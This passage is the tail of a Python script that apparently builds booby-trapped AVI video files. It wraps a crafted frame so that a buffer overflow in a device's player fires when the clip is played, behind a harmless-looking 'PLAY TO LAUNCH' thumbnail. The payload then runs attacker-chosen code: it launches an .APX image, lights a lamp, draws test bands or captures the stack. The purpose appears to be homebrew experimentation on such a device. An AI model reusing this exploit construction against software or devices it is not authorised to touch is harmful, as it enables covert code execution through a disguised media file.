Mh1dVvlnldVTulnbtleZCTIODhx9RwPP0RtdVtninbVTiaJoZHIJDuY0DAAPkADhY6IOb3qo909178vuu/udnedm7GN23xnHqvuir6yhLzQ1
dRTF4w/syOZuH0ODysZEGVTXGtpWSspayphZL+0bHK5of+uDyvya4Vk7HMnq6iRjg0Oa+RxBDc7Qcn0ycfTKxkQZArqsStlFVP3Wx9oP7hyG
Y27c/THGPpwsdERRERQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREH/2Q==
""".split()))   # 320x240 baseline JPEG preview ("PLAY TO LAUNCH"); content is cosmetic, must decode


def _load_mkavi():
    import importlib.util as _u, pathlib as _p
    s = _u.spec_from_file_location('mkavi', _p.Path(__file__).resolve().parent / 'mkavi.py')
    m = _u.module_from_spec(s); s.loader.exec_module(m); return m


def avi_on_play(blob, payload_index=ON_PLAY_FRAME):
    """Wrap `blob` as frame `payload_index` of a playable MJPEG AVI (THUMBNAIL_JPEG elsewhere), so the
    overflow fires when the clip is PLAYED, not when the page opens.  `blob` must be built with
    return_slot=RETURN_SLOT_PLAY.  Reuses mkavi.avi (the proven multi-frame assembler)."""
    assert payload_index >= 2 and payload_index % 2 == 0, "payload frame must be even and >= 2 (buffer A)"
    mkavi = _load_mkavi()
    frames = [THUMBNAIL_JPEG] * mkavi.FRAMES
    frames[payload_index] = blob
    return mkavi.avi(frames, [bytes(1600)] * mkavi.FRAMES)


if __name__ == '__main__':
    argv = sys.argv[1:]
    pos = [a for a in argv if not a.startswith('-')]
    if not pos:
        sys.exit(__doc__)
    out = pos[0]
    apx = pos[1] if len(pos) > 1 else None
    on_play = '--on-play' in argv
    slot = RETURN_SLOT_PLAY if on_play else RETURN_SLOT
    when = f'on play (frame {ON_PLAY_FRAME})' if on_play else 'on page open (frame 0)'

    if apx:                                   # launch a whole .APX image
        clean_sp = '--clean-sp' in argv
        capture = '--capture' in argv
        timer_retry = '--no-timer-retry' not in argv
        frame, entry, ranges, codelen = launch_frame(apx, clean_sp, timer_retry, return_slot=slot, capture=capture)
        open(out, 'wb').write(avi_on_play(frame) if on_play else avi(frame))
        print(f"wrote {out} (launch {apx}); {when}; entry {entry:#x}, stub {CODE_ADDR:#x} ({codelen} B), "
              f"return slot {slot:#x}" + ("" if timer_retry else " [single timer write]")
              + (" (clean SP)" if clean_sp else ""))
        for address, contents in ranges:
            print(f"  range {address:#010x}..{address + len(contents):#010x} ({len(contents)} bytes)")
        if capture:
            print(f"  once it runs: .venv/bin/python tools/apxd.py read {CAPTURE:x} {CAPTURE_LEN:x} stack.bin")
    else:                                     # run a small bit of our own code
        if '--capture' in argv:
            sys.exit('--capture needs an APX: the image is what lets the computer read the result')
        lamp = '--lamp' in argv
        draw = not lamp and '--marker' not in argv
        frame = code_frame(draw, lamp, return_slot=(slot if on_play else None))
        open(out, 'wb').write(avi_on_play(frame) if on_play else avi(frame))
        kind = 'light the lamp (PB0)' if lamp else 'draw six grey bands' if draw else 'marker only'
        print(f"wrote {out} ({kind}); {when}; code at {CODE_ADDR:#x}, return slot {slot:#x}")
